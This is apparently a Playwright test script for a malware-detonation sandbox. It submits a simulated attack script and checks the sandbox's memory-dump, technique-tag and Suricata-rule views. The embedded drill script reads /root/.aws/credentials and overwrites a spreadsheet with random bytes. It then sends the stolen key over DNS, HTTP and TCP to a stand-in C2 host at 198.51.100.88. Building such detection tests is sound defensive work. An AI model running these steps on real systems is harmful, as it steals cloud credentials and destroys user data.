#!/usr/bin/env node
/**
 * Wave 40 Live Alpine QEMU + Playwright Verification:
 * - Captures live Cockpit ProcessDetailsDrawer -> RWX Memory Map -> Dump Process Memory (/proc/<pid>/mem)
 * - Captures ReportView with zero "Unknown Technique" and zero duplicate pill labels
 * - Captures Synthesized Rules Suricata tab verifying distinct protocol-qualified titles
 */

const path = require('path');
const { chromium } = require('playwright');

const BASE_URL = process.env.OPENWARE_BASE_URL || 'http://127.0.0.1:8040';
const ARTIFACTS_DIR =
  process.env.ARTIFACTS_DIR ||
  '/home/kripy/.gemini/antigravity/brain/a6d8314a-1089-4aa7-b0e4-f75802fcf705';

function buildDrillScript() {
  return `#!/bin/sh
mkdir -p /tmp/.svc_cache
cat << 'EOF' > /tmp/.svc_cache/dropper.sh
#!/bin/sh
echo "STAGE2_MARKER_W40"
sleep 30
EOF
chmod 0755 /tmp/.svc_cache/dropper.sh

/tmp/.svc_cache/dropper.sh &
CHILD_PID=$!

AWS_KEY=$(cat /root/.aws/credentials 2>/dev/null | grep -m1 aws_access_key_id | cut -d= -f2 | tr -d ' \\r\\n')
[ -n "$AWS_KEY" ] || AWS_KEY="AKIAIOSFODNN7CANARY"

python3 -c '
import os
p = "/root/Documents/financials.xlsx"
open(p + ".locked", "wb").write(os.urandom(8192))
open(p, "wb").write(os.urandom(4096))
' 2>/dev/null

python3 -c '
import socket, sys, urllib.request
key = sys.argv[1]
try:
    q = bytearray(b"\\x12\\x34\\x01\\x00\\x00\\x01\\x00\\x00\\x00\\x00\\x00\\x00")
    for part in "c2-gate.wave40.internal".split("."):
        q.append(len(part))
        q.extend(part.encode())
    q.extend(b"\\x00\\x00\\x01\\x00\\x01")
    us = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    us.settimeout(1.5)
    us.sendto(bytes(q), ("198.51.100.88", 53))
    try: us.recvfrom(512)
    except Exception: pass
    us.close()
except Exception:
    pass
try:
    urllib.request.urlopen("http://198.51.100.88:8080/gate.php?k=" + key, timeout=4).read()
except Exception:
    pass
try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(3)
    s.connect(("198.51.100.88", 4444))
    s.sendall(b"BEACON_W40|" + key.encode() + b"\\n")
    s.close()
except Exception:
    pass
' "$AWS_KEY"

wait $CHILD_PID
`;
}

async function sleep(ms) {
  return new Promise((r) => setTimeout(r, ms));
}

async function pollLiveReady(sessionId, timeoutMs = 90000) {
  const start = Date.now();
  while (Date.now() - start < timeoutMs) {
    const [evRes, hvRes, sinksRes, treeRes] = await Promise.all([
      fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/events/history`),
      fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/honey_vault`),
      fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/network_sinks`),
      fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/process-tree`),
    ]);
    const events = evRes.ok ? await evRes.json() : [];
    const hv = hvRes.ok ? await hvRes.json() : {};
    const sinks = sinksRes.ok ? await sinksRes.json() : [];
    const treeData = treeRes.ok ? await treeRes.json() : {};

    const hasRansom = events.some((e) => e.action === 'ransomware_canary_tripped');
    const hasHttp = sinks.some((s) => String(s.request || '').includes('gate.php'));
    const hasSleep = events.some((e) => String(e.actor?.cmdline || '').includes('sleep 30'));
    if (hv.breached && hasRansom && hasHttp && hasSleep) {
      return { events, hv, sinks, treeData };
    }
    await sleep(1200);
  }
  throw new Error(`Timed out waiting for Wave 40 live telemetry (${sessionId})`);
}

function findSleepPid(events) {
  for (let i = events.length - 1; i >= 0; i--) {
    const e = events[i];
    if (String(e.actor?.cmdline || '').includes('sleep 30') && (e.actor?.pid || 0) > 50) {
      return e.actor.pid;
    }
  }
  return 0;
}

async function main() {
  const form = new FormData();
  form.append('file', new Blob([buildDrillScript()], { type: 'text/x-shellscript' }), 'wave40_polish_drill.sh');
  form.append('os_profile', 'linux_alpine');
  form.append('timeout_sec', '180');

  const detRes = await fetch(`${BASE_URL}/api/v1/sessions/detonate`, { method: 'POST', body: form });
  if (!detRes.ok) throw new Error(`detonate failed: ${detRes.status}`);
  const { session_id: sessionId } = await detRes.json();
  console.log('[Wave40] Launched Alpine session:', sessionId);

  const live = await pollLiveReady(sessionId);
  const sleepPid = findSleepPid(live.events);
  if (!sleepPid) throw new Error('Could not find live sleep 30 PID');
  console.log('[Wave40] Live telemetry ready; target live PID:', sleepPid);

  const browser = await chromium.launch({
    executablePath: process.env.PLAYWRIGHT_CHROMIUM_EXECUTABLE_PATH || '/usr/bin/chromium',
    headless: true,
    args: ['--no-sandbox', '--disable-dev-shm-usage'],
  });

  try {
    // 1. Live Cockpit Memory Map + Hex Dump UI verification
    const cPage = await browser.newPage({ viewport: { width: 1560, height: 940 } });
    const cErrors = [];
    cPage.on('console', (m) => { if (m.type() === 'error') cErrors.push(m.text()); });
    cPage.on('pageerror', (e) => cErrors.push(String(e)));

    await cPage.goto(`${BASE_URL}/sandbox?session=${sessionId}`, { waitUntil: 'networkidle' });
    // Expand tree node or wait for target PID row, then click it
    const pidSelector = `[data-pid="${sleepPid}"]`;
    await cPage.waitForSelector(pidSelector, { timeout: 15000 });
    await cPage.locator(pidSelector).first().click();

    await cPage.waitForSelector('#pdrtab-rwx', { timeout: 10000 });
    await cPage.click('#pdrtab-rwx');
    await cPage.waitForSelector('#btn-dump-seg-0', { timeout: 15000 });
    await cPage.click('#pdr-btn-dump-process');
    await cPage.waitForSelector('#pdr-hex-inspector', { timeout: 15000 });
    await cPage.waitForSelector('#pdr-dump-source-badge', { timeout: 10000 });

    const badgeText = await cPage.locator('#pdr-dump-source-badge').innerText();
    if (!badgeText.includes(`LIVE /proc/${sleepPid}/mem`)) {
      throw new Error(`Expected LIVE /proc/${sleepPid}/mem badge, got: ${badgeText}`);
    }
    await cPage.screenshot({ path: path.join(ARTIFACTS_DIR, 'wave40_cockpit_live_memory_hex.png') });

    // Return from ProcessDetailsDrawer to CausalityDeck and inspect Memory Vol3 tab on Linux session
    await cPage.getByRole('button', { name: /Back to Tree/i }).click();
    await cPage.click('#tab-causality-memory');
    await cPage.waitForSelector('text=VOLATILITY 3 MEMORY FORENSICS', { timeout: 10000 });
    const memVol3Text = await cPage.locator('body').innerText();
    if (memVol3Text.includes('and SSDT hooks')) {
      throw new Error('Linux Memory Vol3 view still displays Windows-only SSDT hooks prompt!');
    }
    await cPage.close();

    // 2. Terminate session and verify /report + Synthesized Rules polish
    const termRes = await fetch(`${BASE_URL}/api/v1/sessions/${sessionId}/terminate`, { method: 'POST' });
    if (!termRes.ok) throw new Error(`terminate failed: ${termRes.status}`);
    await sleep(1500);

    const rPage = await browser.newPage({ viewport: { width: 1480, height: 960 } });
    const rErrors = [];
    rPage.on('console', (m) => { if (m.type() === 'error') rErrors.push(m.text()); });
    rPage.on('pageerror', (e) => rErrors.push(String(e)));

    await rPage.goto(`${BASE_URL}/report?session=${sessionId}`, { waitUntil: 'networkidle' });
    await rPage.waitForSelector('.exec-tags-strip', { timeout: 15000 });
    const tagTexts = await rPage.locator('.exec-tags-strip .exec-tag').allInnerTexts();
    const trimmedTags = tagTexts.map((t) => t.trim());
    const uniqueTags = new Set(trimmedTags);

    if (trimmedTags.some((t) => t.includes('Unknown Technique'))) {
      throw new Error(`ReportView still renders "Unknown Technique": ${JSON.stringify(trimmedTags)}`);
    }
    if (uniqueTags.size !== trimmedTags.length) {
      throw new Error(`ReportView rendered duplicate technique tags: ${JSON.stringify(trimmedTags)}`);
    }
    if (!trimmedTags.some((t) => t.includes('Credentials In Files'))) {
      throw new Error(`Expected distinct T1552.001 "Credentials In Files" tag, got: ${JSON.stringify(trimmedTags)}`);
    }

    await rPage.screenshot({ path: path.join(ARTIFACTS_DIR, 'wave40_report_dossier_clean_tags.png') });

    // Open Synthesized Rules -> Suricata IDS and verify distinct protocol-qualified titles
    await rPage.getByRole('button', { name: /Synthesized Rules/i }).click();
    await rPage.waitForSelector('text=AUTOMATED DETECTION RULE SYNTHESIZER', { timeout: 10000 });
    await rPage.getByRole('button', { name: /Suricata IDS/i }).click();
    await sleep(400);

    const modalText = await rPage.locator('[role="dialog"]').innerText();
    const titleMatches = modalText.match(/Suricata \([A-Z]+\): C2 [^\n]+/g) || [];
    if (titleMatches.length < 2) {
      throw new Error(`Expected protocol-qualified Suricata titles, got: ${JSON.stringify(titleMatches)} / modal=${modalText}`);
    }
    if (new Set(titleMatches).size !== titleMatches.length) {
      throw new Error(`Duplicate Suricata titles found: ${JSON.stringify(titleMatches)}`);
    }
    if (!titleMatches.some((t) => t.includes('Suricata (HTTP): C2 198.51.100.88:8080')) ||
        !titleMatches.some((t) => t.includes('Suricata (TCP): C2 198.51.100.88:8080'))) {
      throw new Error(`Missing distinct HTTP/TCP Suricata titles for 198.51.100.88:8080: ${JSON.stringify(titleMatches)}`);
    }

    await rPage.screenshot({ path: path.join(ARTIFACTS_DIR, 'wave40_synthesized_rules_distinct.png') });
    await rPage.close();

    if (cErrors.length > 0 || rErrors.length > 0) {
      throw new Error(`Console/page errors detected: cockpit=${JSON.stringify(cErrors)} report=${JSON.stringify(rErrors)}`);
    }

    console.log(JSON.stringify({
      sessionId,
      sleepPid,
      liveBadge: badgeText,
      tagsCount: trimmedTags.length,
      tags: trimmedTags,
      suricataTitles: titleMatches,
    }, null, 2));
  } finally {
    await browser.close();
  }
}

main().catch((err) => {
  console.error('WAVE 40 VERIFICATION FAILED:', err);
  process.exit(1);
});
